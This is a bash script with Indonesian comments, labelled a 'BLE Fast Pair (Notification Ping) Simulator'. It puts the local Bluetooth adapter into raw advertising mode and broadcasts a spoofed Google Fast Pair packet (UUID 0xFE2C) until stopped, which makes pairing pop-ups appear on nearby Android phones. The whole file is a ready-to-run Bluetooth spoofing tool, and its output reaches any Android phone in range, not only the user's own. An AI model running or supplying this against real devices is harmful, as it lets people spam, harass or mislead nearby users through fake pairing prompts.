#!/bin/bash

echo "=================================================="
echo "    BLE Fast Pair (Notification Ping) Simulator"
echo "=================================================="
echo ""

# Periksa apakah script dijalankan sebagai root (wajib untuk raw bluetooth command)
if [ "$EUID" -ne 0 ]; then
  echo "[-] Error: Script ini butuh akses hardware Bluetooth."
  echo "    Harap jalankan dengan sudo (Contoh: sudo bash ble_ping.sh)"
  exit 1
fi

# Fungsi cleanup untuk mematikan bluetooth advertising saat user menekan Ctrl+C
cleanup() {
    echo ""
    echo "[*] Mendapatkan sinyal berhenti (Ctrl+C)..."
    echo "[*] Menghentikan pemancaran BLE Advertising..."
    # Mematikan leadv (Low Energy Advertising)
    sudo hciconfig hci0 noleadv
    echo "[+] Selesai. Adapter dikembalikan ke kondisi normal."
    exit 0
}

# Menangkap (trap) sinyal Ctrl+C agar memanggil fungsi cleanup
trap cleanup SIGINT

# 1. Menyalakan adapter bluetooth (hci0)
echo "[*] Menginisialisasi adapter Bluetooth (hci0)..."
sudo hciconfig hci0 up

if [ $? -ne 0 ]; then
  echo "[-] Gagal mengakses hci0. Pastikan Bluetooth tidak diblokir (rfkill) atau hardware terpasang."
  exit 1
fi

# 2. Mengirim payload spoofing Fast Pair ke adapter
echo "[*] Merakit paket Fast Pair (UUID 0xFE2C)..."
# Penjelasan command hcitool:
# cmd 0x08 0x0008 = OGF(LE Controller), OCF(Set Advertising Data)
# 1E = Panjang Payload (30 bytes)
sudo hcitool -i hci0 cmd 0x08 0x0008 1E 02 01 06 03 03 2C FE 16 16 2C FE 00 78 33 22 11 00 00 00 00 00 00 00 00 00 00 00 00 00

# 3. Mulai memancarkan sinyal ke udara
echo "[*] Mengaktifkan pemancaran sinyal (Broadcasting)..."
sudo hciconfig hci0 leadv 0

echo "--------------------------------------------------"
echo "[+] PEMANCARAN AKTIF! (Sedang mencari perangkat di sekitar)"
echo "[+] Silakan cek layar HP Android Anda, pop-up akan muncul."
echo "[!] Tekan Ctrl+C kapan saja untuk mematikan ping."
echo "--------------------------------------------------"

# Loop agar script terus berjalan dan memancarkan sinyal sampai dihentikan manual
while true; do
    sleep 1
done
